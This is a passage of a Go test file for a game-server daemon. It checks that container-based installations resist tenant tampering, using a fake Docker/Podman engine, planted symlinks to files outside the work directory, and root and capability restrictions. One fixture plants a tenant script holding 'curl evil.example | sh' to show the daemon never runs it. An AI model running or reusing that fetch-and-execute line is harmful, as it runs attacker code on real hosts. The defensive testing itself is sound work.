//go:build linux || darwin

package processmanager

import (
	"archive/tar"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"github.com/gameap/daemon/internal/app/config"
	"github.com/gameap/daemon/internal/app/domain"
	"github.com/gameap/daemon/internal/app/fsutil"
	"github.com/moby/moby/api/types/container"
	"github.com/pkg/errors"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"golang.org/x/sys/unix"
)

const (
	fakeContainerID = "0123456789ab"
	// fakeImageID is the image the installation container was created from,
	// as Docker tells it, and fakeLibpodImageID as Podman tells it.
	fakeImageID       = "sha256:" + fakeLibpodImageID
	fakeLibpodImageID = "2f5c0b8d6e1a4f3c9b7d8e6f5a4c3b2a1908f7e6d5c4b3a29180f7e6d5c4b3a2"
	// fakeProbeID is the container Docker installations read their image
	// through, see Docker.imageArchive.
	fakeProbeID = "fedcba987654"
)

// fakeEngine answers what an installation asks of a container engine, in the
// Docker API and in the libpod one, and records what it was asked. What its
// hooks do to the server directory is what the installation container did.
type fakeEngine struct {
	serverDir string
	exitCode  int
	// rootful has the engine tell that root of a container is root of the
	// node. It is rootless by default. remapped has Docker tell that it remaps
	// the users of containers, as its userns-remap does.
	rootful  bool
	remapped bool
	// removeFails has the engine fail to remove the container that ran, as
	// Docker's "device or resource busy" does.
	removeFails bool
	// failOn has the engine fail the request of that event: "create",
	// "create image", "read", "archive", "inspect image" or "start". A
	// container that fails to start runs nothing.
	failOn string
	// imagePasswd is the /etc/passwd of the image, which the archive endpoint
	// sends, see defaultImagePasswd. noImagePasswd has the image hold none,
	// and imagePasswdEntry has the archive hold that entry in its place.
	imagePasswd      string
	noImagePasswd    bool
	imagePasswdEntry *tar.Header
	// imageVolumes are the volumes the image declares. Podman creates them
	// empty with the installation container and fills them only when it
	// starts it: until then its archive endpoint has nothing in them. Docker
	// fills those of the container it reads the image through when it creates
	// it.
	imageVolumes []string
	// mountedPasswd, when set, is what the archive endpoint of Docker sends as
	// /etc/passwd of the installation container: that of the server directory,
	// which Docker mounts over /etc where the image makes /mnt/server a
	// symlink to it. A container of the image that mounts nothing, and Podman,
	// send imagePasswd.
	mountedPasswd string

	// beforeCreate runs when the daemon removes the container an earlier
	// installation may have left, the last request before it creates its own.
	beforeCreate func()
	// onRead runs when the daemon reads a file of the container that has been
	// created.
	onRead func()
	// onArchive runs when the installation script is copied into the
	// container.
	onArchive func()
	// onStart runs when the container starts.
	onStart func()
	// onRemove runs when the daemon removes the container that ran, before
	// it sweeps the server directory.
	onRemove func()
	// waiting, when set, is closed once the daemon waits for the container,
	// and the wait then lasts until the daemon gives up on it.
	waiting chan struct{}

	mu      sync.Mutex
	events  []string
	created *createdContainer
	archive *receivedArchive
	// probe is the container Docker was asked to read the image through, see
	// Docker.imageArchive, and probeVolumesRemoved whether it was removed with
	// its volumes.
	probe               *createdContainer
	probeVolumesRemoved bool
	// volumesKept are the removals of the installation container, by their
	// events, "remove" and "remove-stale", that leave its anonymous volumes on
	// the node, as the engine reads the request, see removesVolumes.
	volumesKept []string
	// passwdReads tells, for each read of /etc/passwd, what it was read in:
	// "image", a container of the image that mounts nothing, or "installation
	// container".
	passwdReads []string
	// infoRequests counts the times the engine was asked what it runs the
	// users of containers as.
	infoRequests int
	// legacyScript records, at creation and at start, whether the server
	// directory held anything under the name of the installation script.
	legacyScript []bool
}

type createdContainer struct {
	name            string
	image           string
	user            string
	cmd             []string
	mountSource     string
	mounts          int
	noNewPrivileges bool
	capDrop         []string
}

type receivedArchive struct {
	dir   string
	files []archiveFile
}

type archiveFile struct {
	name     string
	typeflag byte
	mode     int64
	uid      int
	gid      int
	content  string
}

func (e *fakeEngine) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	if e.serveImageProbe(w, r) || e.serveLibpodInspect(w, r) {
		return
	}

	path := r.URL.Path
	podman := strings.Contains(path, "/libpod/")
	ours := "/containers/" + fakeContainerID

	switch {
	case strings.HasSuffix(path, "/_ping"):
		w.WriteHeader(http.StatusOK)
	case r.Method == http.MethodPost && (strings.HasSuffix(path, "/images/create") || strings.HasSuffix(path, "/images/pull")):
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "{\"status\":\"pulled\"}\n")
	case r.Method == http.MethodPost && strings.HasSuffix(path, "/containers/create"):
		e.create(w, r, podman)
	case r.Method == http.MethodPut && strings.HasSuffix(path, ours+"/archive"):
		e.putArchive(w, r)
	case r.Method == http.MethodGet && strings.HasSuffix(path, ours+"/archive"):
		e.getArchive(w, r, "installation container", e.installationPasswd(podman), e.unfilled(podman, r))
	case r.Method == http.MethodPost && strings.HasSuffix(path, ours+"/start"):
		e.start(w)
	case r.Method == http.MethodPost && strings.HasSuffix(path, ours+"/wait"):
		e.wait(w, r, podman)
	case r.Method == http.MethodGet && strings.HasSuffix(path, ours+"/logs"):
		w.WriteHeader(http.StatusOK)
	case r.Method == http.MethodGet && strings.HasSuffix(path, "/info"):
		e.info(w, podman)
	case r.Method == http.MethodDelete && strings.HasSuffix(path, ours):
		e.recordRemoval("remove", r)

		if e.onRemove != nil {
			e.onRemove()
		}

		if e.removeFails {
			engineError(w, "unable to remove filesystem: device or resource busy")

			return
		}

		w.WriteHeader(http.StatusNoContent)
	case r.Method == http.MethodDelete && strings.Contains(path, "/containers/gameap-install-"):
		e.recordRemoval("remove-stale", r)

		if e.beforeCreate != nil {
			e.beforeCreate()
		}

		notFound(w)
	default:
		notFound(w)
	}
}

// info tells, in the form of the engine, whether root of a container is root
// of the node, and for Docker whether it remaps the users of containers.
func (e *fakeEngine) info(w http.ResponseWriter, podman bool) {
	e.mu.Lock()
	e.infoRequests++
	e.mu.Unlock()

	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusOK)

	if podman {
		_, _ = fmt.Fprintf(w, `{"host":{"security":{"rootless":%t}}}`, !e.rootful)

		return
	}

	options := `["name=seccomp,profile=builtin","name=rootless","name=cgroupns"]`

	switch {
	case e.remapped:
		options = `["name=apparmor","name=seccomp,profile=builtin","name=userns","name=cgroupns"]`
	case e.rootful:
		options = `["name=seccomp,profile=builtin","name=cgroupns"]`
	}

	_, _ = fmt.Fprintf(w, `{"SecurityOptions":%s}`, options)
}

// unfilled reports whether the path the archive of the installation
// container is asked for by r lies below a volume the image declares, which
// Podman has not filled yet, see imageVolumes.
func (e *fakeEngine) unfilled(podman bool, r *http.Request) bool {
	path := r.URL.Query().Get("path")

	return podman && slices.ContainsFunc(e.imageVolumes, func(volume string) bool {
		return strings.HasPrefix(path, strings.TrimSuffix(volume, "/")+"/")
	})
}

// serveLibpodInspect answers what Podman is asked of the installation
// container and of its image, see Podman.imageVolumeOver. It reports whether
// the request was one of those.
func (e *fakeEngine) serveLibpodInspect(w http.ResponseWriter, r *http.Request) bool {
	path := r.URL.Path

	switch {
	case r.Method != http.MethodGet || !strings.Contains(path, "/libpod/"):
		return false
	case strings.HasSuffix(path, "/containers/"+fakeContainerID+"/json"):
		e.inspectLibpod(w)
	case strings.HasSuffix(path, "/images/"+fakeLibpodImageID+"/json"):
		e.inspectImage(w)
	default:
		return false
	}

	return true
}

// inspectLibpod tells what the installation container is, as Podman does: the
// image it was created from, by id.
func (e *fakeEngine) inspectLibpod(w http.ResponseWriter) {
	e.record("inspect")

	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusOK)
	_, _ = fmt.Fprintf(w, `{"Id":%q,"Image":%q,"ImageName":"localhost/installer:1"}`,
		fakeContainerID, fakeLibpodImageID)
}

// inspectImage tells what Podman knows of the image of the installation
// container: the volumes it declares, among the rest of its configuration.
func (e *fakeEngine) inspectImage(w http.ResponseWriter) {
	e.record("inspect image")

	if e.failOn == "inspect image" {
		engineError(w, "image not known")

		return
	}

	volumes := map[string]struct{}{}
	for _, volume := range e.imageVolumes {
		volumes[volume] = struct{}{}
	}

	config := map[string]any{"Cmd": []string{"/bin/sh"}, "WorkingDir": "/"}
	if len(volumes) > 0 {
		config["Volumes"] = volumes
	}

	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusOK)
	_ = json.NewEncoder(w).Encode(map[string]any{"Id": fakeLibpodImageID, "Config": config})
}

func notFound(w http.ResponseWriter) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusNotFound)
	_, _ = io.WriteString(w, `{"message":"no such container"}`)
}

func (e *fakeEngine) record(event string) {
	e.mu.Lock()
	defer e.mu.Unlock()

	e.events = append(e.events, event)
}

// recordRemoval records the removal r of the installation container as event,
// and notes it in volumesKept where it leaves the anonymous volumes of the
// container.
func (e *fakeEngine) recordRemoval(event string, r *http.Request) {
	e.mu.Lock()
	defer e.mu.Unlock()

	e.events = append(e.events, event)

	if !removesVolumes(r) {
		e.volumesKept = append(e.volumesKept, event)
	}
}

// removesVolumes reports whether the removal of a container r asks the engine
// to remove the anonymous volumes of the container with it, as the engine reads
// the request: Docker takes v, and the libpod endpoint of Podman takes volumes
// and ignores v, which only its Docker-compatible endpoint reads.
func removesVolumes(r *http.Request) bool {
	if strings.Contains(r.URL.Path, "/libpod/") {
		return engineBool(r, "volumes")
	}

	return engineBool(r, "v")
}

// engineBool reads the boolean parameter key of the query of r as the engine
// does: Podman as gorilla/schema decodes it, taking "on" and what
// strconv.ParseBool takes for true, Docker taking any value but "", "0", "no",
// "false" and "none" for true.
func engineBool(r *http.Request, key string) bool {
	value := r.URL.Query().Get(key)

	if strings.Contains(r.URL.Path, "/libpod/") {
		parsed, err := strconv.ParseBool(value)

		return value == "on" || (err == nil && parsed)
	}

	switch strings.ToLower(strings.TrimSpace(value)) {
	case "", "0", "no", "false", "none":
		return false
	default:
		return true
	}
}

func (e *fakeEngine) observeLegacyScript() {
	_, err := os.Lstat(filepath.Join(e.serverDir, installScriptName))
	e.legacyScript = append(e.legacyScript, err == nil)
}

func (e *fakeEngine) create(w http.ResponseWriter, r *http.Request, podman bool) {
	created, err := decodeCreated(r, podman)

	e.mu.Lock()
	e.events = append(e.events, "create")
	e.created = created
	e.observeLegacyScript()
	e.mu.Unlock()

	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)

		return
	}

	if e.failOn == "create" {
		engineError(w, "no space left on device")

		return
	}

	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusCreated)
	_, _ = fmt.Fprintf(w, `{"Id":%q,"Warnings":[]}`, fakeContainerID)
}

// serveImageProbe answers what a Docker installation asks to read its image,
// see Docker.imageArchive: the image the installation container was created
// from, and the creation, the archive and the removal of the container it
// reads the image through. It reports whether the request was one of those.
func (e *fakeEngine) serveImageProbe(w http.ResponseWriter, r *http.Request) bool {
	path := r.URL.Path
	probe := "/containers/" + fakeProbeID

	switch {
	case strings.Contains(path, "/libpod/"):
		return false
	case r.Method == http.MethodPost && strings.HasSuffix(path, "/containers/create") &&
		strings.HasSuffix(r.URL.Query().Get("name"), installImageProbeSuffix):
		e.createProbe(w, r)
	case r.Method == http.MethodGet && strings.HasSuffix(path, "/containers/"+fakeContainerID+"/json"):
		e.inspect(w)
	case r.Method == http.MethodGet && strings.HasSuffix(path, probe+"/archive"):
		e.getArchive(w, r, "image", e.imagePasswd, false)
	case r.Method == http.MethodDelete && strings.HasSuffix(path, probe):
		e.mu.Lock()
		e.events = append(e.events, "remove image")
		e.probeVolumesRemoved = removesVolumes(r)
		e.mu.Unlock()

		w.WriteHeader(http.StatusNoContent)
	case r.Method == http.MethodDelete && strings.HasSuffix(path, installImageProbeSuffix):
		e.record("remove-stale image")
		notFound(w)
	default:
		return false
	}

	return true
}

// installationPasswd is the /etc/passwd the archive endpoint sends for the
// installation container, see mountedPasswd.
func (e *fakeEngine) installationPasswd(podman bool) string {
	if !podman && e.mountedPasswd != "" {
		return e.mountedPasswd
	}

	return e.imagePasswd
}

// createProbe creates the container a Docker installation reads its image
// through, see Docker.imageArchive.
func (e *fakeEngine) createProbe(w http.ResponseWriter, r *http.Request) {
	created, err := decodeCreated(r, false)

	e.mu.Lock()
	e.events = append(e.events, "create image")
	e.probe = created
	e.mu.Unlock()

	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)

		return
	}

	if e.failOn == "create image" {
		engineError(w, "no space left on device")

		return
	}

	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusCreated)
	_, _ = fmt.Fprintf(w, `{"Id":%q,"Warnings":[]}`, fakeProbeID)
}

// inspect tells what the installation container is, as Docker does: the image
// it was created from, by id.
func (e *fakeEngine) inspect(w http.ResponseWriter) {
	e.record("inspect")

	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusOK)
	_, _ = fmt.Fprintf(w, `{"Id":%q,"Image":%q,"Name":"/gameap-install-test"}`, fakeContainerID, fakeImageID)
}

// engineError answers as an engine that failed, in the form both engines use.
func engineError(w http.ResponseWriter, message string) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(http.StatusInternalServerError)
	_, _ = fmt.Fprintf(w, `{"message":%q}`, message)
}

// decodeCreated reads the container r asks the engine to create. Podman takes
// its name in the spec, Docker in the query.
func decodeCreated(r *http.Request, podman bool) (*createdContainer, error) {
	if podman {
		var spec struct {
			Name            string   `json:"name"`
			Image           string   `json:"image"`
			User            string   `json:"user"`
			Command         []string `json:"command"`
			NoNewPrivileges bool     `json:"no_new_privileges"`
			CapDrop         []string `json:"cap_drop"`
			Mounts          []struct {
				Source string `json:"source"`
			} `json:"mounts"`
		}

		if err := json.NewDecoder(r.Body).Decode(&spec); err != nil {
			return nil, err
		}

		created := &createdContainer{
			name:            spec.Name,
			image:           spec.Image,
			user:            spec.User,
			cmd:             spec.Command,
			mounts:          len(spec.Mounts),
			noNewPrivileges: spec.NoNewPrivileges,
			capDrop:         spec.CapDrop,
		}
		if len(spec.Mounts) > 0 {
			created.mountSource = spec.Mounts[0].Source
		}

		return created, nil
	}

	var req container.CreateRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		return nil, err
	}

	created := &createdContainer{name: r.URL.Query().Get("name")}

	if req.Config != nil {
		created.image = req.Image
		created.user = req.User
		created.cmd = req.Cmd
		created.mounts = len(req.Volumes)
	}

	if req.HostConfig != nil {
		created.noNewPrivileges = slices.Contains(req.HostConfig.SecurityOpt, installNoNewPrivileges)
		created.capDrop = req.HostConfig.CapDrop
		created.mounts += len(req.HostConfig.Mounts) + len(req.HostConfig.Binds) + len(req.HostConfig.VolumesFrom)

		if len(req.HostConfig.Mounts) > 0 {
			created.mountSource = req.HostConfig.Mounts[0].Source
		}
	}

	return created, nil
}

func (e *fakeEngine) putArchive(w http.ResponseWriter, r *http.Request) {
	received := &receivedArchive{dir: r.URL.Query().Get("path")}
	reader := tar.NewReader(r.Body)

	for {
		header, err := reader.Next()
		if errors.Is(err, io.EOF) {
			break
		}

		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)

			return
		}

		content, err := io.ReadAll(reader)
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)

			return
		}

		received.files = append(received.files, archiveFile{
			name:     header.Name,
			typeflag: header.Typeflag,
			mode:     header.Mode,
			uid:      header.Uid,
			gid:      header.Gid,
			content:  string(content),
		})
	}

	e.mu.Lock()
	e.events = append(e.events, "archive")
	e.archive = received
	e.mu.Unlock()

	if e.onArchive != nil {
		e.onArchive()
	}

	if e.failOn == "archive" {
		engineError(w, "container is not in a state to take an archive")

		return
	}

	w.WriteHeader(http.StatusOK)
}

// defaultImagePasswd is the /etc/passwd of the image of the fake engine: steam
// is a user other than root, as in the images of game installers.
const defaultImagePasswd = "root:x:0:0:root:/root:/bin/sh\nsteam:x:1000:1000::/home/steam:/bin/sh\n"

// getArchive sends a file of a container as both engines do: a tar stream of
// the entry, with its stat in a header the Docker client requires. The
// container holds /etc/passwd alone, with passwd in it. from tells what was
// read, see passwdReads.
// getArchive sends passwd as /etc/passwd of what it is read in, from. Where
// unfilled is set the path is in a volume nothing has been put in yet.
func (e *fakeEngine) getArchive(w http.ResponseWriter, r *http.Request, from, passwd string, unfilled bool) {
	path := r.URL.Query().Get("path")

	e.mu.Lock()
	e.events = append(e.events, "read "+path)
	e.passwdReads = append(e.passwdReads, from)
	e.mu.Unlock()

	if e.onRead != nil {
		e.onRead()
	}

	switch {
	case e.failOn == "read":
		engineError(w, "container is not in a state to be read")

		return
	case path != imagePasswdPath || e.noImagePasswd || unfilled:
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusNotFound)
		_, _ = io.WriteString(w, `{"message":"Could not find the file /etc/passwd in container"}`)

		return
	}

	header := &tar.Header{Name: "passwd", Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(passwd))}
	if e.imagePasswdEntry != nil {
		header = e.imagePasswdEntry
	}

	stat, err := json.Marshal(container.PathStat{
		Name: header.Name, Size: header.Size, Mode: header.FileInfo().Mode(), LinkTarget: header.Linkname,
	})
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)

		return
	}

	w.Header().Set("X-Docker-Container-Path-Stat", base64.StdEncoding.EncodeToString(stat))
	w.Header().Set("Content-Type", "application/x-tar")
	w.WriteHeader(http.StatusOK)

	archive := tar.NewWriter(w)
	_ = archive.WriteHeader(header)

	if header.Typeflag == tar.TypeReg && e.imagePasswdEntry == nil {
		_, _ = io.WriteString(archive, passwd)
	}

	_ = archive.Close()
}

func (e *fakeEngine) start(w http.ResponseWriter) {
	e.mu.Lock()
	e.events = append(e.events, "start")
	e.observeLegacyScript()
	e.mu.Unlock()

	if e.failOn == "start" {
		engineError(w, "OCI runtime create failed")

		return
	}

	if e.onStart != nil {
		e.onStart()
	}

	w.WriteHeader(http.StatusNoContent)
}

func (e *fakeEngine) wait(w http.ResponseWriter, r *http.Request, podman bool) {
	e.record("wait")

	if e.waiting != nil {
		close(e.waiting)
		<-r.Context().Done()

		return
	}

	w.WriteHeader(http.StatusOK)

	if podman {
		// The libpod endpoint answers with the bare exit code.
		_, _ = fmt.Fprintln(w, e.exitCode)

		return
	}

	_, _ = fmt.Fprintf(w, `{"StatusCode":%d}`, e.exitCode)
}

// engineLog is what the engine was asked, see fakeEngine.
type engineLog struct {
	events              []string
	created             *createdContainer
	archive             *receivedArchive
	probe               *createdContainer
	probeVolumesRemoved bool
	volumesKept         []string
	passwdReads         []string
	legacyScript        []bool
	infoRequests        int
}

func (e *fakeEngine) seen() engineLog {
	e.mu.Lock()
	defer e.mu.Unlock()

	return engineLog{
		events:              slices.Clone(e.events),
		created:             e.created,
		archive:             e.archive,
		probe:               e.probe,
		probeVolumesRemoved: e.probeVolumesRemoved,
		volumesKept:         slices.Clone(e.volumesKept),
		passwdReads:         slices.Clone(e.passwdReads),
		legacyScript:        slices.Clone(e.legacyScript),
		infoRequests:        e.infoRequests,
	}
}

func (e *fakeEngine) asked(event string) bool {
	return slices.Contains(e.seen().events, event)
}

type containerInstaller interface {
	Install(ctx context.Context, server *domain.Server, out io.Writer) (domain.Result, error)
}

// containerEngines build the process manager of an engine and point it at the
// engine of the test.
var containerEngines = map[string]func(t *testing.T, cfg *config.Config, engine http.Handler) containerInstaller{
	"docker": func(t *testing.T, cfg *config.Config, engine http.Handler) containerInstaller {
		t.Helper()

		server := httptest.NewServer(engine)
		t.Cleanup(server.Close)

		cfg.ProcessManager.Config = map[string]string{
			"host":        "tcp://" + server.Listener.Addr().String(),
			"api_version": "1.47",
		}

		return NewDocker(cfg, nil, nil)
	},
	"podman": func(t *testing.T, cfg *config.Config, engine http.Handler) containerInstaller {
		t.Helper()

		// The path of a unix socket is short by its nature, and the temporary
		// directory of a test is not.
		socketDir, err := os.MkdirTemp("", "gpm")
		require.NoError(t, err)
		t.Cleanup(func() { _ = os.RemoveAll(socketDir) })

		socket := filepath.Join(socketDir, "p.sock")

		listener, err := net.Listen("unix", socket)
		require.NoError(t, err)

		server := &http.Server{Handler: engine}
		go func() { _ = server.Serve(listener) }()
		t.Cleanup(func() { _ = server.Close() })

		cfg.ProcessManager.Config = map[string]string{"socket_path": "unix://" + socket}

		return NewPodman(cfg, nil, nil)
	},
}

// containerInstallStand is a work directory with the directory of one game
// server that is installed by a container, and next to the work directory a
// directory of the node no installation may touch.
type containerInstallStand struct {
	cfg    *config.Config
	server *domain.Server
	// gameMod is the metadata of the game mod of the server.
	gameMod   map[string]any
	serverDir string
	outside   string
	secret    string
	engine    *fakeEngine
}

// givenContainerInstallStand prepares the installation of a server that runs
// as serverUser, with vars added to the ones that make a container install it.
func givenContainerInstallStand(t *testing.T, serverUser string, vars map[string]string) *containerInstallStand {
	t.Helper()

	base := t.TempDir()
	workPath := filepath.Join(base, "work")
	serverDir := filepath.Join(workPath, "servers", "test")
	outside := filepath.Join(base, "outside")
	secret := filepath.Join(outside, "passwd")

	require.NoError(t, os.MkdirAll(serverDir, 0o755))
	require.NoError(t, os.Mkdir(outside, 0o755))
	require.NoError(t, os.WriteFile(secret, []byte(outsideScriptContent), 0o600))

	serverVars := map[string]string{
		keyDockerInstallationImage:  "debian:12-slim",
		keyDockerInstallationScript: installScript,
	}
	for key, value := range vars {
		serverVars[key] = value
	}

	gameMod := map[string]any{}

	return &containerInstallStand{
		cfg:       &config.Config{WorkPath: workPath},
		server:    createContainerTestServer(serverVars, gameMod, serverUser),
		gameMod:   gameMod,
		serverDir: serverDir,
		outside:   outside,
		secret:    secret,
		engine:    &fakeEngine{serverDir: serverDir, imagePasswd: defaultImagePasswd},
	}
}

func createContainerTestServer(vars map[string]string, gameMod map[string]any, serverUser string) *domain.Server {
	return domain.NewServer(
		1,
		true,
		domain.ServerInstalled,
		false,
		"Test Server",
		"test-uuid-1234",
		"test1234",
		domain.Game{Metadata: map[string]any{}},
		domain.GameMod{Metadata: gameMod},
		"127.0.0.1",
		27015,
		27016,
		27017,
		"password",
		"/servers/test",
		serverUser,
		"./game_server -port {port}",
		"",
		"",
		"",
		false,
		time.Time{},
		vars,
		domain.Settings{},
		time.Time{},
		0,
		0,
	)
}

func (s *containerInstallStand) path(name string) string {
	return filepath.Join(s.serverDir, name)
}

func (s *containerInstallStand) install(
	t *testing.T, ctx context.Context, newEngine func(*testing.T, *config.Config, http.Handler) containerInstaller,
) (domain.Result, error, string) {
	t.Helper()

	out := &bytes.Buffer{}
	result, err := newEngine(t, s.cfg, s.engine).Install(ctx, s.server, out)

	return result, err, out.String()
}

func (s *containerInstallStand) assertOutsideUntouched(t *testing.T) {
	t.Helper()

	entries, err := os.ReadDir(s.outside)
	require.NoError(t, err)
	require.Len(t, entries, 1, "nothing may be created out of the work directory")

	info, err := os.Lstat(s.secret)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode(), "the file out of the work directory keeps its type and mode")

	content, err := os.ReadFile(s.secret)
	require.NoError(t, err)
	assert.Equal(t, outsideScriptContent, string(content))
}

// The installation script reaches the container through the filesystem of the
// container itself, copied there before the container starts. The server
// directory, which the tenant may write while the container is created, holds
// no script the container runs: what stands under the name an earlier daemon
// used is removed, and the container runs the script of the daemon whatever
// the tenant put there.
func TestContainerInstall_RunsTheScriptCopiedIntoTheContainer(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name  string
		plant func(t *testing.T, s *containerInstallStand)
	}{
		{
			name:  "nothing_stands_under_its_name",
			plant: func(*testing.T, *containerInstallStand) {},
		},
		{
			name: "server_directory_is_not_there_yet",
			plant: func(t *testing.T, s *containerInstallStand) {
				t.Helper()

				require.NoError(t, os.RemoveAll(filepath.Join(s.cfg.WorkPath, "servers")))
			},
		},
		{
			name: "link_to_a_file_outside_stands_under_its_name",
			plant: func(t *testing.T, s *containerInstallStand) {
				t.Helper()

				require.NoError(t, os.Symlink(s.secret, s.path(installScriptName)))
			},
		},
		{
			name: "link_to_a_missing_file_outside_stands_under_its_name",
			plant: func(t *testing.T, s *containerInstallStand) {
				t.Helper()

				require.NoError(t, os.Symlink(filepath.Join(s.outside, "cron.d-job"), s.path(installScriptName)))
			},
		},
		{
			name: "script_of_the_tenant_stands_under_its_name",
			plant: func(t *testing.T, s *containerInstallStand) {
				t.Helper()

				script := []byte("#!/bin/sh\ncurl evil.example | sh\n# and a long tail")
				require.NoError(t, os.WriteFile(s.path(installScriptName), script, 0o755))
			},
		},
	}

	for _, tt := range tests {
		for engineName, newEngine := range containerEngines {
			t.Run(tt.name+"/"+engineName, func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})
				tt.plant(t, stand)

				result, err, out := stand.install(t, context.Background(), newEngine)

				require.NoError(t, err, out)
				assert.Equal(t, domain.SuccessResult, result)
				stand.assertOutsideUntouched(t)

				seen := stand.engine.seen()
				assert.Equal(t, []string{"remove-stale", "create", "archive", "start", "wait", "remove"}, seen.events)
				assert.Equal(t, []bool{false, false}, seen.legacyScript,
					"the server directory holds no script when the container is created and when it starts")

				require.NotNil(t, seen.archive)
				assert.Equal(t, "/", seen.archive.dir)
				assert.Equal(t, []archiveFile{{
					name:     "tmp/gameap_install.sh",
					typeflag: tar.TypeReg,
					mode:     0o755,
					uid:      1000,
					gid:      1000,
					content:  installScriptOnDisk,
				}}, seen.archive.files)

				require.NotNil(t, seen.created)
				assert.Equal(t, []string{"/bin/bash", "-e", "/tmp/gameap_install.sh"}, seen.created.cmd)
				assert.Equal(t, stand.serverDir, seen.created.mountSource)

				_, err = os.Lstat(stand.path(installScriptName))
				require.ErrorIs(t, err, os.ErrNotExist)

				info, err := os.Lstat(stand.serverDir)
				require.NoError(t, err)
				assert.True(t, info.IsDir())
				assert.Contains(t, out, "Checked the files the installation left in the server directory.")
			})
		}
	}
}

// Unless the configuration names a user, the installation container runs as
// the game server container does, with nothing to gain privileges by.
func TestContainerInstall_DefaultUserIsTheGameServerUser(t *testing.T) {
	t.Parallel()

	if os.Geteuid() == 0 {
		t.Skip("as root, a server without a user runs as root; see TestContainerInstallAsRoot_DefaultUser")
	}

	current, err := user.Current()
	require.NoError(t, err)

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "", nil)

			_, err, out := stand.install(t, context.Background(), newEngine)

			require.NoError(t, err, out)

			seen := stand.engine.seen()
			require.NotNil(t, seen.created)
			assert.Equal(t, current.Uid+":"+current.Gid, seen.created.user)
			assert.True(t, seen.created.noNewPrivileges)
			assert.Equal(t, []string{"ALL"}, seen.created.capDrop)
			assert.NotContains(t, out, "runs as root")

			require.NotNil(t, seen.archive)
			require.Len(t, seen.archive.files, 1)
			assert.Equal(t, current.Uid, strconv.Itoa(seen.archive.files[0].uid))
			assert.Equal(t, current.Gid, strconv.Itoa(seen.archive.files[0].gid))
		})
	}
}

// A user the configuration names is used as it is named. Root is warned
// about, and keeps the capabilities an installation as root may need but the
// ones that would reach the node while it runs: making a device node in the
// server directory, setting a file capability there. Any other user drops
// them all.
func TestContainerInstall_ConfiguredUser(t *testing.T) {
	t.Parallel()

	rootCapDrop := []string{"CAP_MKNOD", "CAP_SETFCAP"}

	tests := []struct {
		user        string
		root        bool
		wantCapDrop []string
	}{
		{user: "root", root: true, wantCapDrop: rootCapDrop},
		{user: "0", root: true, wantCapDrop: rootCapDrop},
		{user: "0:0", root: true, wantCapDrop: rootCapDrop},
		{user: "root:1000", root: true, wantCapDrop: rootCapDrop},
		{user: "1000", wantCapDrop: []string{"ALL"}},
		{user: "1000:1000", wantCapDrop: []string{"ALL"}},
		{user: "steam", wantCapDrop: []string{"ALL"}},
	}

	for _, tt := range tests {
		for engineName, newEngine := range containerEngines {
			t.Run(tt.user+"/"+engineName, func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: tt.user})

				_, err, out := stand.install(t, context.Background(), newEngine)

				require.NoError(t, err, out)

				created := stand.engine.seen().created
				require.NotNil(t, created)
				assert.Equal(t, tt.user, created.user)
				assert.True(t, created.noNewPrivileges, "no-new-privileges is set whoever the container runs as")
				assert.Equal(t, tt.wantCapDrop, created.capDrop)

				if tt.root {
					assert.Contains(t, out, "Warning: the installation container runs as root, as docker_installation_user "+
						strconv.Quote(tt.user)+" in the server variables asks.")
				} else {
					assert.NotContains(t, out, "runs as root")
				}

				// Only a daemon that runs as root can give the server directory
				// to root, and only root of a container on the kernel of the node
				// is root of the node.
				if tt.root && os.Geteuid() == 0 && containerRootIsNodeRoot {
					assert.Contains(t, out, "Locked the server directory")
					assert.Contains(t, out, "Unlocked the server directory")
				} else {
					assert.NotContains(t, out, "Locked the server directory")
					assertMode(t, stand.serverDir, os.ModeDir|0o755)
				}
			})
		}
	}
}

// The container engine resolves the path of the server directory itself when
// it mounts it. A container that may run as root, as root or as a user only
// the image knows the uid of, gets it mounted only where nobody but root, or
// the daemon's own user, can change where the path leads. A user given by a
// number other than 0 is not held to that: on Linux, it gets nothing through
// another mount that it could not reach as itself, and on macOS, whatever user
// a container runs as, its mounts reach what the user that runs the virtual
// machine may.
func TestContainerInstall_RootRefusedWhereThePathCanBeChanged(t *testing.T) {
	t.Parallel()

	layouts := map[string]func(t *testing.T, s *containerInstallStand){
		"servers_directory_writable_by_others": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Chmod(filepath.Join(s.cfg.WorkPath, "servers"), 0o777))
		},
		"work_directory_writable_by_group": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Chmod(s.cfg.WorkPath, 0o775))
		},
	}

	users := []struct {
		user        string
		wantRefusal string
	}{
		{user: "root", wantRefusal: "into an installation container that runs as root"},
